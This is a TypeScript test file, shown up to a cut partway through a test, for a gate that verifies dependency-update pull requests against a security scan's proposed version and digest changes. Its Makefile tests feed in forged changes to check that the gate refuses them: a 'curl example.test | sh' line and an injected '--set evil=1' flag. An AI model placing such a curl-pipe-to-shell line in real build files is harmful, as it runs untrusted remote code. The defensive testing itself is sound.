import { describe, expect, it } from 'vitest';
import { TOOLCHAIN_FILES } from '../apps/factory/src/github/made.ts';
import { pinBranchFor } from '../apps/factory/src/github/pin-branch.ts';
import type { Move as PinStepMove } from '../apps/runner/src/pins.ts';
import {
  type Changed,
  carriedOn,
  chartPinAt,
  exactText,
  hunkLines,
  type MoveIO,
  type MoveResult,
  namedMoves,
  proveMove,
  rawEntries,
  type ScanMove,
} from './move.ts';

// The scan's moves of a day and main's files, as the scratch copies had them (tests 1 to 5, 8a, 11 and 13 of patching),
// and the forgeries each must refuse (N3, N4, N5).

const digest = (c: string) => `sha256:${c.repeat(64)}`;
const D_OLD = digest('a');
const D_NEW = digest('b');
const D_OTHER = digest('c');

const FACTORY = 'the-roganator/cv-software-factory';
const APP = 'the-roganator/cv-worlds-worst-website';
const POSTGRES = 'deploy/base/postgres/statefulset.yaml';
const PROMETHEUS = 'deploy/base/telemetry/prometheus.yaml';
const OTEL = 'deploy/base/telemetry/otel-collector.yaml';
const POD_LOGS = 'deploy/base/pod-logs/pod-logs.yaml';
const LOKI = 'deploy/base/telemetry/loki.yaml';
const KYVERNO = 'deploy/base/kyverno/values.yaml';
const LOCK = 'pnpm-lock.yaml';

const application = (chart: string, version: string) =>
  [
    'apiVersion: argoproj.io/v1alpha1',
    'kind: Application',
    'spec:',
    '  source:',
    `      chart: ${chart}`,
    `      targetRevision: ${version}`,
    '',
  ].join('\n');

const lockfile = (grpc: string, protobuf: string) =>
  [
    "lockfileVersion: '9.0'",
    'packages:',
    `  '@grpc/grpc-js@${grpc}':`,
    '    resolution: {integrity: sha512-a}',
    `  protobufjs@${protobuf}:`,
    '    resolution: {integrity: sha512-b}',
    '',
  ].join('\n');

const MAIN: Record<string, string> = {
  [POSTGRES]: [
    'spec:',
    '  containers:',
    `          image: postgres:18.6-alpine3.24@${D_OLD}`,
    '          name: postgres',
    '',
  ].join('\n'),
  [PROMETHEUS]: application('prometheus', '29.35.0'),
  [OTEL]: application('opentelemetry-collector', '0.174.0'),
  [POD_LOGS]: application('opentelemetry-collector', '0.174.0'),
  [LOKI]: application('loki', '18.13.7'),
  [KYVERNO]: [
    'admissionController:',
    `  image: reg.kyverno.io/kyverno/kyverno:v1.19.1@${D_OLD}`,
    'backgroundController:',
    `  image: reg.kyverno.io/kyverno/background-controller:v1.19.1@${D_OLD}`,
    '',
  ].join('\n'),
  [LOCK]: lockfile('1.14.5', '7.6.5'),
  'package.json': '{ "dependencies": { "@grpc/grpc-js": "^1.14.5" } }\n',
};

const counts = (critical = 0) => ({ CRITICAL: critical, HIGH: 1, MEDIUM: 0, LOW: 0, UNKNOWN: 0 });
/** A finding a move clears as the state gives it: Trivy's rating (`severity`) and its type of the result. */
const critical = (trivy: 'CRITICAL' | 'HIGH' = 'CRITICAL', type = 'helm'): ScanMove['findings'][number] => ({
  advisory: 'CVE-2026-0001',
  severity: trivy,
  type,
  package: 'loki',
  installed: '18.13.7',
  file: LOKI,
  line: 6,
  fix: 'chart loki 21.2.3 (a major)',
  firstSeen: '2026-11-10T06:00:00Z',
});
let index = 0;
/** One of the scan's moves, as the worker's read gives it. */
const move = (over: Partial<ScanMove>): ScanMove => ({
  repository: FACTORY,
  name: '',
  pins: [],
  from: '',
  to: '',
  major: false,
  clears: counts(),
  leaves: counts(),
  newToday: 0,
  lane: 'worker',
  lockfile: false,
  index: ++index,
  findings: [],
  ...over,
});
/** A lockfile's move: public by its file alone, its package and versions in what the state gives. */
const packageMove = (name: string, from: string, to: string, line: number, critical = 0): ScanMove =>
  move({
    repository: APP,
    name: `a package in \`${LOCK}\``,
    pins: [{ file: LOCK, line: 0 }],
    lockfile: true,
    lane: 'worker',
    clears: counts(critical),
    mark: `mark-${name}`,
    withheld: { package: name, from, to: `version ${to}`, pins: [{ file: LOCK, line }] },
  });

const KYVERNO_ADMISSION = 'reg.kyverno.io/kyverno/kyverno';
const KYVERNO_BACKGROUND = 'reg.kyverno.io/kyverno/background-controller';

const SCAN: ScanMove[] = [
  move({
    name: 'postgres',
    pins: [{ file: POSTGRES, line: 3 }],
    from: '18.6-alpine3.24',
    to: `image 18.7-alpine3.24@${D_NEW}`,
  }),
  move({ name: 'prometheus', pins: [{ file: PROMETHEUS, line: 6 }], from: '29.35.0', to: 'chart prometheus 29.47.2' }),
  move({
    name: 'opentelemetry-collector',
    pins: [
      { file: POD_LOGS, line: 6 },
      { file: OTEL, line: 6 },
    ],
    from: '0.174.0',
    to: 'chart opentelemetry-collector 0.178.3',
  }),
  move({
    name: 'loki',
    pins: [{ file: LOKI, line: 6 }],
    from: '18.13.7',
    to: 'chart loki 21.2.3 (a major)',
    major: true,
  }),
  move({
    name: 'reg.kyverno.io/kyverno/kyverno',
    pins: [{ file: KYVERNO, line: 2 }],
    from: 'v1.19.1',
    to: `image v1.20.0@${D_NEW}`,
  }),
  move({
    name: 'reg.kyverno.io/kyverno/background-controller',
    pins: [{ file: KYVERNO, line: 4 }],
    from: 'v1.19.1',
    to: `image v1.20.0@${D_NEW}`,
  }),
];
const APP_SCAN: ScanMove[] = [
  packageMove('@grpc/grpc-js', '1.14.5', '1.14.7', 3),
  packageMove('protobufjs', '7.6.5', '7.6.6', 5, 1),
];

/** The pin step, as the line runs it: each package to its version in the lockfile, and grpc's range in package.json. */
const step =
  (asked: PinStepMove[][] = []): MoveIO['derive'] =>
  async (moves) => {
    asked.push([...moves]);
    let lock = MAIN[LOCK] as string;
    let manifest: string | undefined;
    for (const each of moves) {
      lock = lock.replace(`${each.name}@${each.from}`, `${each.name}@${each.to}`);
      if (each.name === '@grpc/grpc-js') manifest = (MAIN['package.json'] as string).replace(each.from, each.to);
    }
    return new Map([[LOCK, lock], ...(manifest ? [['package.json', manifest] as [string, string]] : [])]);
  };

/** A change: each file's text on main and at the merge, modified in place unless said. */
function change(heads: Record<string, string>, extra: Partial<Changed>[] = []): Changed[] {
  return [
    ...Object.entries(heads).map(([path, head]) => ({
      path,
      status: 'M',
      modes: ['100644', '100644'] as [string, string],
      base: MAIN[path] ?? '',
      head,
    })),
    ...extra.map((each) => ({ path: '', status: 'M', modes: ['100644', '100644'] as [string, string], ...each })),
  ];
}

const modified = (path: string, base: string, head: string): Changed => ({
  path,
  status: 'M',
  modes: ['100644', '100644'],
  base,
  head,
});
const io = (derive = step()): MoveIO => ({ base: (path) => MAIN[path], derive });
/** The gate's proof of a change whose description names these of the scan's moves (`namedMoves`). */
const proveNamed = async (changed: Changed[], names: string[], scan: ScanMove[], read: MoveIO) => {
  // Every move here is its own name's alone, so which group carries it is never asked.
  const named = namedMoves(scan, names, () => {
    throw new Error('no name here is two moves');
  });
  return Array.isArray(named) ? proveMove(changed, named, read) : named;
};
const prove = (changed: Changed[], names: string[], scan: ScanMove[] = SCAN): Promise<MoveResult> =>
  proveNamed(changed, names, scan, io());
/** A lockfile's move is named by its mark, as its public name is every package's in that file. */
const proveApp = (changed: Changed[], names: string[], derive = step(), scan = APP_SCAN) =>
  proveNamed(
    changed,
    names.map((name) => `mark-${name}`),
    scan,
    io(derive),
  );
const swap = (path: string, from: string, to: string) => (MAIN[path] as string).replace(from, to);
const reasonOf = (result: MoveResult) =>
  'reason' in result ? result.reason : 'none' in result ? result.none : `passed as ${result.rule}`;

describe('a move: the scan’s moves, made by the gate on main, the same as the pull request', () => {
  it('passes a third-party image under deploy/ (test 1)', async () => {
    const result = await prove(
      change({ [POSTGRES]: swap(POSTGRES, `18.6-alpine3.24@${D_OLD}`, `18.7-alpine3.24@${D_NEW}`) }),
      ['postgres'],
    );
    expect(result).toEqual({ rule: 'move', title: expect.stringContaining('postgres to 18.7-alpine3.24') });
  });

  it('passes a chart within its major, whatever its rendering (test 2)', async () => {
    expect(await prove(change({ [PROMETHEUS]: swap(PROMETHEUS, '29.35.0', '29.47.2') }), ['prometheus'])).toMatchObject(
      {
        rule: 'move',
      },
    );
  });

  it('passes one chart at two Applications, both moved (test 3)', async () => {
    const moved = { [OTEL]: swap(OTEL, '0.174.0', '0.178.3'), [POD_LOGS]: swap(POD_LOGS, '0.174.0', '0.178.3') };
    expect(await prove(change(moved), ['opentelemetry-collector'])).toMatchObject({ rule: 'move' });
  });

  it('names a major that clears no Critical `major` (test 4), and one that clears a Critical `move`', async () => {
    const moved = change({ [LOKI]: swap(LOKI, '18.13.7', '21.2.3') });
    expect(await prove(moved, ['loki'])).toMatchObject({
      rule: 'major',
      title: expect.stringContaining('a major that clears no Critical by Trivy’s rating: loki'),
    });
    const clearing = SCAN.map((m) => (m.name === 'loki' ? { ...m, clears: counts(1), findings: [critical()] } : m));
    expect(await prove(moved, ['loki'], clearing)).toMatchObject({ rule: 'move' });
  });

  it('names a major `major` when its only Critical is its publisher’s, or Node’s own', async () => {
    const moved = change({ [LOKI]: swap(LOKI, '18.13.7', '21.2.3') });
    // The move counts a Critical, by the publisher's rating; Trivy rated the finding High.
    const published = SCAN.map((m) =>
      m.name === 'loki' ? { ...m, clears: counts(1), findings: [critical('HIGH')] } : m,
    );
    expect(await prove(moved, ['loki'], published)).toMatchObject({ rule: 'major' });
    const nodes = SCAN.map((m) =>
      m.name === 'loki' ? { ...m, clears: counts(1), findings: [critical('CRITICAL', 'node')] } : m,
    );
    expect(await prove(moved, ['loki'], nodes)).toMatchObject({ rule: 'major' });
  });

  it('passes several of the day’s moves in one pull request, Kyverno’s own among them (test 5)', async () => {
    const kyverno = (MAIN[KYVERNO] as string).replaceAll(`v1.19.1@${D_OLD}`, `v1.20.0@${D_NEW}`);
    const changed = change({ [KYVERNO]: kyverno, [PROMETHEUS]: swap(PROMETHEUS, '29.35.0', '29.47.2') });
    const result = await prove(changed, [KYVERNO_ADMISSION, KYVERNO_BACKGROUND, 'prometheus']);
    expect(result).toMatchObject({ rule: 'move', title: expect.stringContaining('3 moves') });
  });

  it('is `major` when any move it carries is a major that clears no Critical', async () => {
    const result = await prove(
      change({ [LOKI]: swap(LOKI, '18.13.7', '21.2.3'), [PROMETHEUS]: swap(PROMETHEUS, '29.35.0', '29.47.2') }),
      ['loki', 'prometheus'],
    );
    expect(result).toMatchObject({ rule: 'major' });
  });
});

describe('a routine update: a move no finding asks for, made and compared as any other', () => {
  const NONE = { CRITICAL: 0, HIGH: 0, MEDIUM: 0, LOW: 0, UNKNOWN: 0 };
  /** The day with Kyverno's background controller merely behind, its admission controller's move a finding's still. */
  const day = SCAN.map((m) =>
    m.name === 'reg.kyverno.io/kyverno/background-controller' ? { ...m, clears: NONE, leaves: NONE } : m,
  );
  const line = (text: string, at: number, to: string) =>
    text
      .split('\n')
      .map((each, i) => (i === at - 1 ? each.replace(`v1.19.1@${D_OLD}`, to) : each))
      .join('\n');
  const kyverno = MAIN[KYVERNO] as string;

  it('passes the pull request of a file’s routine updates while its fix is in another, and the fix’s while they are', async () => {
    const routine = await prove(change({ [KYVERNO]: line(kyverno, 4, `v1.20.0@${D_NEW}`) }), [KYVERNO_BACKGROUND], day);
    expect(routine).toEqual({
      rule: 'move',
      title:
        'The scan’s move of reg.kyverno.io/kyverno/background-controller to v1.20.0, made by the gate on main and the same as the pull request',
    });
    const fix = await prove(change({ [KYVERNO]: line(kyverno, 2, `v1.20.0@${D_NEW}`) }), [KYVERNO_ADMISSION], day);
    expect(fix).toMatchObject({
      rule: 'move',
      title: expect.stringContaining('move of reg.kyverno.io/kyverno/kyverno'),
    });
    // Once one has merged, the other is the same move on main as it is then.
    const merged = line(kyverno, 2, `v1.20.0@${D_NEW}`);
    const after = [modified(KYVERNO, merged, line(merged, 4, `v1.20.0@${D_NEW}`))];
    const named = day.filter((m) => m.name === KYVERNO_BACKGROUND);
    expect(
      await proveMove(after, named, { ...io(), base: (path) => (path === KYVERNO ? merged : MAIN[path]) }),
    ).toMatchObject({ rule: 'move', title: expect.stringContaining('move of reg.kyverno.io/kyverno/background') });
  });

  it('holds a routine update to the scan’s target and to its pins, as it holds a fix', async () => {
    expect(
      reasonOf(await prove(change({ [KYVERNO]: line(kyverno, 4, `v1.20.1@${D_NEW}`) }), [KYVERNO_BACKGROUND], day)),
    ).toMatch(/deploy\/base\/kyverno\/values\.yaml:4 is .* where the scan's moves make/);
    expect(
      reasonOf(await prove(change({ [KYVERNO]: line(kyverno, 4, `v1.20.0@${D_OTHER}`) }), [KYVERNO_BACKGROUND], day)),
    ).toMatch(/where the scan's moves make/);
    // A pull request that names both must make both as the scan does.
    const both = kyverno.replaceAll(`v1.19.1@${D_OLD}`, `v1.20.0@${D_NEW}`);
    expect(await prove(change({ [KYVERNO]: both }), [KYVERNO_ADMISSION, KYVERNO_BACKGROUND], day)).toMatchObject({
      rule: 'move',
      title: expect.stringContaining('2 moves'),
    });
    const half = line(line(kyverno, 2, `v1.20.0@${D_NEW}`), 4, `v1.19.9@${D_NEW}`);
    expect(reasonOf(await prove(change({ [KYVERNO]: half }), [KYVERNO_ADMISSION, KYVERNO_BACKGROUND], day))).toMatch(
      /values\.yaml:4 is/,
    );
  });

  it('names a routine update across a major `major`: it clears no Critical, as it clears nothing', async () => {
    const behind = SCAN.map((m) => (m.name === 'loki' ? { ...m, clears: NONE } : m));
    const result = await prove(change({ [LOKI]: swap(LOKI, '18.13.7', '21.2.3') }), ['loki'], behind);
    // Its title says what it is, in place of a rating of findings it does not have.
    expect(result).toEqual({
      rule: 'major',
      title:
        'The scan’s move of loki to 21.2.3, made by the gate on main and the same as the pull request; a major that clears no Critical by Trivy’s rating: loki',
    });
    // Beside a finding's major in one pull request, each is named for what it is.
    const two = [
      ...behind,
      move({
        name: 'tempo',
        pins: [{ file: PROMETHEUS, line: 6 }],
        from: '29.35.0',
        to: 'chart prometheus 30.0.0 (a major)',
        major: true,
      }),
    ].filter((m) => m.name !== 'prometheus');
    const both = await prove(
      change({ [LOKI]: swap(LOKI, '18.13.7', '21.2.3'), [PROMETHEUS]: swap(PROMETHEUS, '29.35.0', '30.0.0') }),
      ['loki', 'tempo'],
      two,
    );
    expect(both).toMatchObject({
      rule: 'major',
      title: expect.stringContaining('; a major that clears no Critical by Trivy’s rating: loki, tempo'),
    });
  });

  it('passes a routine update of the app’s lockfile, its package from the state’s record, made by the pin step', async () => {
    const routine: ScanMove = { ...packageMove('@grpc/grpc-js', '1.14.5', '1.14.7', 3), clears: NONE, leaves: NONE };
    const scan = [routine, APP_SCAN[1] as ScanMove];
    const asked: PinStepMove[][] = [];
    const result = await proveApp(
      change({ [LOCK]: lockfile('1.14.7', '7.6.5'), 'package.json': swap('package.json', '1.14.5', '1.14.7') }),
      ['@grpc/grpc-js'],
      step(asked),
      scan,
    );
    expect(result).toEqual({
      rule: 'move',
      title:
        'The scan’s move of a package in `pnpm-lock.yaml`, made by the gate on main and the same as the pull request',
    });
    // Asked as the line's pin step is.
    expect(asked).toEqual([[{ ecosystem: 'npm', name: '@grpc/grpc-js', from: '1.14.5', to: '1.14.7', fixed: [] }]]);
  });
});

describe('a routine update of a package whose old entry a parent keeps', () => {
  const NONE = { CRITICAL: 0, HIGH: 0, MEDIUM: 0, LOW: 0, UNKNOWN: 0 };
  /** A lockfile that resolves zod for the manifest, and for `holder`, which pins it at 4.2.0 exactly. */
  const lock = (direct: string) =>
    [
      "lockfileVersion: '9.0'",
      'importers:',
      '  .:',
      '    dependencies:',
      '      zod:',
      `        specifier: ^${direct}`,
      `        version: ${direct}`,
      'packages:',
      '  holder@1.0.0:',
      '    resolution: {integrity: sha512-h}',
      '  zod@4.2.0:',
      '    resolution: {integrity: sha512-z4}',
      ...(direct === '4.2.0' ? [] : [`  zod@${direct}:`, '    resolution: {integrity: sha512-z5}']),
      'snapshots:',
      '  holder@1.0.0:',
      '    dependencies:',
      '      zod: 4.2.0',
      '',
    ].join('\n');
  const [BASE, MOVED] = [lock('4.2.0'), lock('5.1.0')];
  const manifest = (range: string) => `{ "dependencies": { "holder": "^1.0.0", "zod": "${range}" } }\n`;
  /** The scan's move: pinned at the package's entry, line 11, which the lockfile keeps for `holder`. */
  const zod: ScanMove = {
    ...packageMove('zod', '4.2.0', '5.1.0', 11),
    major: true,
    clears: NONE,
    leaves: NONE,
  };
  /** The change as git gives it: the importer's two lines rewritten, and the new entry inserted after the old one's. */
  const changed = (head = MOVED): Changed[] => [
    { ...modified(LOCK, BASE, head), rewrites: [6, 7, 12] },
    modified('package.json', manifest('^4.2.0'), manifest('^5.1.0')),
  ];
  const made = (asked: PinStepMove[][] = []): MoveIO => ({
    base: (path) => (path === LOCK ? BASE : path === 'package.json' ? manifest('^4.2.0') : undefined),
    derive: async (moves) => {
      asked.push([...moves]);
      return new Map([
        [LOCK, MOVED],
        ['package.json', manifest('^5.1.0')],
      ]);
    },
  });

  it('passes as the pin step makes it, the entry a parent keeps left where it is', async () => {
    expect(BASE.split('\n')[10]).toBe('  zod@4.2.0:');
    expect(MOVED.split('\n')[10]).toBe('  zod@4.2.0:');
    const asked: PinStepMove[][] = [];
    expect(await proveMove(changed(), [zod], made(asked))).toEqual({
      rule: 'major',
      title: expect.stringContaining('a major that clears no Critical by Trivy’s rating'),
    });
    expect(asked).toEqual([[{ ecosystem: 'npm', name: 'zod', from: '4.2.0', to: '5.1.0', fixed: [] }]]);
    // Held to the step's bytes as any move: the manifest's copy at another version is refused, by its line alone.
    const other = await proveMove(changed(MOVED.replaceAll('5.1.0', '5.1.1')), [zod], made());
    expect(other).toEqual({ reason: 'pnpm-lock.yaml:6 is not what the pin step writes for the moves it carries' });
  });

  describe('beside a fix that rewrites the peer on its line', () => {
    const browser = 'apps/factory/Dockerfile.browser';
    const playwright = 'mcr.microsoft.com/playwright';
    const AXE = '@axe-core/playwright';
    const CONSOLE = 'apps/console/package.json';
    /** pnpm writes a package's peers beside its version: axe's line names Playwright's core. */
    const files: Record<string, string> = {
      [browser]: `FROM ${playwright}:v1.65.0-noble@${D_OLD} AS browsers\n`,
      [LOCK]: [
        "lockfileVersion: '9.0'",
        'importers:',
        '  apps/console:',
        '    devDependencies:',
        `      '${AXE}':`,
        '        specifier: ^4.14.0',
        '        version: 4.14.0(playwright-core@1.65.0)',
        '      playwright:',
        '        specifier: ^1.65.0',
        '        version: 1.65.0',
        'packages:',
        `  '${AXE}@4.14.0':`,
        '    resolution: {integrity: sha512-x}',
        '  playwright-core@1.65.0:',
        '    resolution: {integrity: sha512-c}',
        '  playwright@1.65.0:',
        '    resolution: {integrity: sha512-p}',
        '',
      ].join('\n'),
      [CONSOLE]: `{ "devDependencies": { "${AXE}": "^4.14.0", "playwright": "^1.65.0" } }\n`,
    };
    const image = move({
      name: playwright,
      pins: [{ file: browser, line: 1 }],
      from: 'v1.65.0-noble',
      to: `image v1.65.1-noble@${D_NEW}`,
    });
    /** The day's routine update of axe, pinned at its entry, which the fix leaves. */
    const axe: ScanMove = {
      ...packageMove(AXE, '4.14.0', '4.14.1', 12),
      repository: FACTORY,
      lane: 'worker',
      clears: NONE,
      leaves: NONE,
    };
    const fixed = (text: string) => text.replaceAll('1.65.0', '1.65.1').replace(D_OLD, D_NEW);
    const updated = (text: string) => text.replaceAll('4.14.0', '4.14.1').replace('sha512-x', 'sha512-y');
    /** The pin step: each move it is asked for, made on main's files, and the files that writes. */
    const read = (asked: PinStepMove[][] = []): MoveIO => ({
      base: (path) => files[path],
      derive: async (moves) => {
        asked.push([...moves]);
        const made = (text: string) => moves.reduce((at, each) => (each.name === AXE ? updated : fixed)(at), text);
        return new Map(heads(made).map((file) => [file.path, file.head as string]));
      },
    });
    const heads = (head: (text: string) => string) =>
      Object.entries(files)
        .map(([path, text]) => modified(path, text, head(text)))
        .filter((file) => file.base !== file.head);
    const docker = {
      ecosystem: 'docker',
      name: playwright,
      from: 'v1.65.0-noble',
      to: `v1.65.1-noble@${D_NEW}`,
    };

    it('passes the fix named alone: the manifest’s copy stays, and the fix is its own move', async () => {
      expect(fixed(files[LOCK] as string).split('\n')[6]).toBe('        version: 4.14.0(playwright-core@1.65.1)');
      const asked: PinStepMove[][] = [];
      expect(await proveMove(heads(fixed), [image], read(asked))).toEqual({
        rule: 'move',
        title: `The scan’s move of ${playwright} to v1.65.1-noble, made by the gate on main and the same as the pull request`,
      });
      expect(asked).toEqual([[docker]]);
    });

    it('passes the update of the manifest’s copy, named with the fix or alone', async () => {
      const asked: PinStepMove[][] = [];
      const both = heads((text) => updated(fixed(text)));
      expect(await proveMove(both, [image, axe], read(asked))).toMatchObject({ rule: 'move' });
      expect(await proveMove(heads(updated), [axe], read(asked))).toMatchObject({ rule: 'move' });
      const routine = { ecosystem: 'npm', name: AXE, from: '4.14.0', to: '4.14.1', fixed: [] };
      expect(asked).toEqual([[docker, routine], [routine]]);
    });

    it('holds a fix that moves the manifest’s copy where it names no routine update of it', async () => {
      const both = heads((text) => updated(fixed(text)));
      expect(reasonOf(await proveMove(both, [image], read()))).toBe(
        "pnpm-lock.yaml:6 is `specifier: ^4.14.1` where the scan's moves make `specifier: ^4.14.0`",
      );
      // And one that moves it to another release than the scan's, beside the fix.
      const other = heads((text) => updated(fixed(text)).replaceAll('4.14.1', '4.14.2'));
      expect(reasonOf(await proveMove(other, [image, axe], read()))).toMatch(
        /is not what the pin step writes for the moves it carries$/,
      );
    });
  });
});

describe('the Makefile’s pin of Argo CD’s chart, which the App writes', () => {
  const MAKEFILE = ['CLUSTER := software-factory', 'ARGOCD_CHART := 10.15.0', 'up:', '\thelm upgrade argocd', ''].join(
    '\n',
  );
  const chart = move({
    name: 'argo-cd',
    pins: [{ file: 'Makefile', line: 2 }],
    from: '10.15.0',
    to: 'chart argo-cd 10.16.2',
  });
  const proveMakefile = (head: string) =>
    proveMove([modified('Makefile', MAKEFILE, head)], [chart], {
      ...io(),
      base: (path) => (path === 'Makefile' ? MAKEFILE : MAIN[path]),
    });

  it('passes the chart’s version moved to the scan’s target, and nothing else of the Makefile', async () => {
    expect(await proveMakefile(MAKEFILE.replace('10.15.0', '10.16.2'))).toEqual({
      rule: 'move',
      title: 'The scan’s move of argo-cd to 10.16.2, made by the gate on main and the same as the pull request',
    });
  });

  it('refuses a second changed line of the Makefile, and the chart moved to any other version', async () => {
    const moved = MAKEFILE.replace('10.15.0', '10.16.2');
    expect(
      reasonOf(await proveMakefile(moved.replace('helm upgrade argocd', 'helm upgrade argocd --set evil=1'))),
    ).toBe("Makefile:4 is `helm upgrade argocd --set evil=1` where the scan's moves make `helm upgrade argocd`");
    expect(reasonOf(await proveMakefile(`${moved}also:\n\tcurl example.test | sh\n`))).toMatch(/^Makefile:5 is /);
    expect(reasonOf(await proveMakefile(moved.replace('software-factory', 'another')))).toMatch(/^Makefile:1 is /);
    expect(reasonOf(await proveMakefile(MAKEFILE.replace('10.15.0', '10.16.3')))).toBe(
      "Makefile:2 is `ARGOCD_CHART := 10.16.3` where the scan's moves make `ARGOCD_CHART := 10.16.2`",
    );
  });
});

describe('a lockfile’s move, made by the line’s pin step on main (tests 8a and 13)', () => {
  const grpc = { [LOCK]: lockfile('1.14.7', '7.6.5'), 'package.json': swap('package.json', '1.14.5', '1.14.7') };

  it('passes the pin step’s own bytes, a Critical’s fix among them, named as the public list names it', async () => {
    const asked: PinStepMove[][] = [];
    const result = await proveApp(change(grpc), ['@grpc/grpc-js'], step(asked));
    expect(result).toEqual({
      rule: 'move',
      title:
        'The scan’s move of a package in `pnpm-lock.yaml`, made by the gate on main and the same as the pull request',
    });
    // Only the move it names: the other package's stays where it is.
    expect(asked).toEqual([[{ ecosystem: 'npm', name: '@grpc/grpc-js', from: '1.14.5', to: '1.14.7', fixed: [] }]]);
    expect(await proveApp(change({ [LOCK]: lockfile('1.14.5', '7.6.6') }), ['protobufjs'])).toMatchObject({
      rule: 'move',
    });
  });

  it('counts a lockfile’s packages in its title rather than name the file for each, two copies of one as one', async () => {
    const both = change({
      [LOCK]: lockfile('1.14.7', '7.6.6'),
      'package.json': swap('package.json', '1.14.5', '1.14.7'),
    });
    expect(await proveApp(both, ['@grpc/grpc-js', 'protobufjs'])).toEqual({
      rule: 'move',
      title:
        'The scan’s 2 moves of 2 packages in `pnpm-lock.yaml`, made by the gate on main and the same as the pull request',
    });
    const copies = [APP_SCAN[0] as ScanMove, { ...(APP_SCAN[0] as ScanMove), index: 50 }];
    expect(await proveMove(change(grpc), copies, io(step()))).toMatchObject({
      title: expect.stringContaining('The scan’s 2 moves of a package in `pnpm-lock.yaml`, made'),
    });
  });

  it('refuses any other bytes, and never says the package or version the scan withholds', async () => {
    for (const forged of [
      { ...grpc, [LOCK]: lockfile('1.14.8', '7.6.5') },
      { [LOCK]: grpc[LOCK] },
      { ...grpc, 'package.json': '{ "dependencies": { "@grpc/grpc-js": "1.14.7" } }\n' },
    ]) {
      const reason = reasonOf(await proveApp(change(forged), ['@grpc/grpc-js']));
      expect(reason).toMatch(/is not what the pin step writes for the moves it carries|leaves package\.json unmoved/);
      expect(reason).not.toMatch(/grpc|protobuf|1\.14/);
    }
  });

  it('passes the lockfile alone where an image of ours carries the package too, as app #56 did (test 13)', async () => {
    // The scan pins protobufjs at the lockfile and at the app's own image, which a deploy moves after the merge.
    const image = 'deploy/images/ours.yaml';
    const both = move({
      ...packageMove('protobufjs', '7.6.5', '7.6.6', 5, 1),
      name: `a package in \`${image}\` and \`${LOCK}\``,
      pins: [
        { file: image, line: 0 },
        { file: LOCK, line: 0 },
      ],
      withheld: {
        package: 'protobufjs',
        from: '7.6.5',
        to: 'version 7.6.6',
        pins: [
          { file: image, line: 2 },
          { file: LOCK, line: 5 },
        ],
      },
    });
    const asked: PinStepMove[][] = [];
    const lock = change({ [LOCK]: lockfile('1.14.5', '7.6.6') });
    expect(await proveApp(lock, ['protobufjs'], step(asked), [both])).toMatchObject({ rule: 'move' });
    expect(asked).toEqual([[{ ecosystem: 'npm', name: 'protobufjs', from: '7.6.5', to: '7.6.6', fixed: [] }]]);
  });

  it('says only that the pin step failed, never its words, which may name the package', async () => {
    const failing: MoveIO['derive'] = async () => {
      throw new Error('@grpc/grpc-js@1.14.7 is younger than minimumReleaseAge');
    };
    expect(reasonOf(await proveApp(change(grpc), ['@grpc/grpc-js'], failing))).toBe(
      'the pin step could not make a package in `pnpm-lock.yaml` on main',
    );
  });

  describe('Node in the app, with the images that run it (tests 10 and 11)', () => {
    const runtime = 'gcr.io/distroless/nodejs24-debian13';
    const dockerfile = [
      `FROM node:24.22.0-alpine3.24@${D_OLD} AS build`,
      'RUN pnpm build',
      `FROM ${runtime}:nonroot@${D_OLD}`,
      '',
    ].join('\n');
    const lock = '[[tools.node]]\nversion = "24.22.0"\nchecksum = "sha256:0"\n';
    const files: Record<string, string> = {
      Dockerfile: dockerfile,
      'mise.toml': 'node = "24.22.0"\n',
      'mise.lock': lock,
    };
    const node = move({
      repository: APP,
      name: 'node',
      lane: 'worker',
      pins: [{ file: 'Dockerfile', line: 1 }],
      from: '24.22.0-alpine3.24',
      to: `image 24.22.3-alpine3.24@${D_NEW}`,
    });
    const distroless = move({
      repository: APP,
      name: runtime,
      lane: 'worker',
      pins: [{ file: 'Dockerfile', line: 3 }],
      from: 'nonroot',
      to: `image nonroot@${D_NEW}`,
    });
    /**
     * The pin step on main's files, as apps/runner/src/pins.ts writes them: Node's move re-pins each image of Node at
     * its tag as the registry has it now (`now`); the runtime's pins it at the move's digest, and brings the Node that
     * digest runs, 24.22.3, where mise.toml pins another.
     */
    const derive =
      (asked: PinStepMove[][], now: string): MoveIO['derive'] =>
      async (moves) => {
        asked.push([...moves]);
        const text = new Map(Object.entries(files));
        const toNode = () => {
          if (text.get('mise.toml') === 'node = "24.22.3"\n') return;
          text.set('mise.toml', 'node = "24.22.3"\n');
          text.set('mise.lock', lock.replace('24.22.0', '24.22.3').replace('sha256:0', 'sha256:3'));
          text.set(
            'Dockerfile',
            (text.get('Dockerfile') as string)
              .replace(`24.22.0-alpine3.24@${D_OLD}`, `24.22.3-alpine3.24@${D_NEW}`)
              .replace(/nonroot@sha256:\w+/, `nonroot@${now}`),
          );
        };
        for (const each of moves) {
          toNode();
          if (each.ecosystem === 'docker')
            text.set('Dockerfile', (text.get('Dockerfile') as string).replace(/nonroot@sha256:\w+/, each.to));
        }
        return new Map([...text].filter(([path, body]) => body !== files[path]));
      };
    const head = dockerfile
      .replace(`24.22.0-alpine3.24@${D_OLD}`, `24.22.3-alpine3.24@${D_NEW}`)
      .replace(`nonroot@${D_OLD}`, `nonroot@${D_NEW}`);
    const changed = [
      modified('Dockerfile', dockerfile, head),
      modified('mise.toml', files['mise.toml'] as string, 'node = "24.22.3"\n'),
      modified('mise.lock', lock, lock.replace('24.22.0', '24.22.3').replace('sha256:0', 'sha256:3')),
    ];
    const read = (asked: PinStepMove[][], now = D_NEW) => ({
      base: (path: string) => files[path],
      derive: derive(asked, now),
    });

    it('passes Node’s move with the runtime image’s on the same Dockerfile, as app #82 did (test 11)', async () => {
      const asked: PinStepMove[][] = [];
      expect(await proveMove(changed, [node, distroless], read(asked))).toMatchObject({
        rule: 'move',
        title: expect.stringContaining('2 moves'),
      });
      expect(asked).toEqual([
        [
          { ecosystem: 'node', name: 'node', from: '24.22.0', to: '24.22.3' },
          { ecosystem: 'docker', name: runtime, from: 'nonroot', to: `nonroot@${D_NEW}` },
        ],
      ]);
      // The runtime at the digest the scan read, whatever the registry's tag says now: its own move pins it.
      expect(await proveMove(changed, [node, distroless], read([], D_OTHER))).toMatchObject({ rule: 'move' });
      const other = [
        { ...changed[0], head: head.replace(`nonroot@${D_NEW}`, `nonroot@${D_OTHER}`) } as Changed,
        ...changed.slice(1),
      ];
      expect(reasonOf(await proveMove(other, [node, distroless], read([], D_OTHER)))).toContain('Dockerfile:3 is');
      // Its Node left behind: mise.toml is the pin step's too.
      expect(reasonOf(await proveMove([changed[0] as Changed], [node, distroless], read([])))).toBe(
        'it leaves mise.toml unmoved, which the moves it carries write',
